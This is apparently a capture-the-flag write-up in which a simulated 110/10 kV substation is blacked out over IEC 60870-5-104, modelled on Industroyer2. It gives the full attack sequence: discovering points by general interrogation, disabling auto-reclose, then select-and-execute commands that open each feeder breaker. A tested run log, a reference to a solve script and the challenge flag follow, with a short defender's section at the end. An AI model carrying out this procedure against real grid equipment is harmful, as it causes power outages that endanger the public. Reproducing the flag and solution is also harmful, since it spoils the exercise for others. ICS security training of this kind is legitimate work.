# Dark Feeder

**Category:** OT · **Difficulty:** Hard · **Protocol:** IEC 60870-5-104 · **Model:** Industroyer2 (2022)

> Kyiv-North is a 110/10 kV substation. Its RTU speaks IEC 60870-5-104 to the Halych Grid dispatch room. A fragment of an attacker's staging config was recovered from a jump host; parts of it are out of date. Black out the 10 kV bus: total served load must read 0 MW for 30 continuous seconds.

Lab (VPN): RTU on `T:2404`, dispatch HMI and scorer on `http://T:8080/`. Handout: `incident-brief.md`, `config.ini`. Engineers' hint: *the feeders fight back.*

## Bug chain
| # | Weakness | Detail |
|---|---|---|
| 1 | IEC-104 has no authentication | Anyone on the network can send commands to the right common address |
| 2 | The point list is discoverable | A general interrogation (C_IC_NA_1) dumps every point |
| 3 | Auto-reclose undoes a simple trip | Each feeder recloses after ~5 s unless its auto-reclose is disabled first |

## Step by step
1. STARTDT on `T:2404`. The common address (ASDU) is **165 (0x00A5)**, from `config.ini`; commands to a wrong address are silently ignored.
2. General interrogation lists: incomer 1001, feeders 1011/1012/1013, auto-reclose enables, total load 2001.
3. The auto-reclose IOAs are **1000 + (code mod 20)**, +1, +2 (the handout's labels are stale).
4. Every command is select-before-execute (SELECT with the S/E bit, then a matching EXECUTE).
5. For each feeder: C_SC_NA_1 SCS=0 to its auto-reclose IOA, **then** C_DC_NA_1 DCS=1 (open) to 1011/1012/1013.
6. The 110 kV incomer (1001) is interlocked (negative ACTCON); Industroyer2 also went for the feeders.
7. Hold 0 MW for 30 s → `GET http://T:8080/api/flag`.

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN
```
[`poc.py`](poc.py) is a stdlib IEC-104 master (STARTDT, GI, select/execute pairs, waits for the 30 s hold).

Tested run:
```
[*] target 10.13.4.10
[*] STARTDT + interrogation done; ASDU/CA = 165
[+] feeder breaker 1011: AR disabled + OPEN issued
[+] feeder breaker 1012: AR disabled + OPEN issued
[+] feeder breaker 1013: AR disabled + OPEN issued
[*] waiting for blackout hold (30 s)...
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=0.6/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=3.6/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=6.7/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=9.7/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=12.8/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=15.8/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=18.8/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=21.9/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=24.9/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=28.0/30
    served=0 MW breakers={'CB_INC': 'CLOSED', 'F1': 'OPEN', 'F2': 'OPEN', 'F3': 'OPEN'} hold=30.0/30
[+] FLAG: OVERPASS{local_kyivnorth_substation_flag_b5d78c}
[+] flag: OVERPASS{local_kyivnorth_substation_flag_b5d78c}
```

## What a solve leaves
RTU log: GI, then SELECT/EXECUTE pairs on the auto-reclose IOAs and the feeders; dispatch load at 0 MW; scorer `/api/flag`.

## Defender's view
IEC 62351 authentication, allowlisting of control masters, and alarms on auto-reclose being disabled remotely.
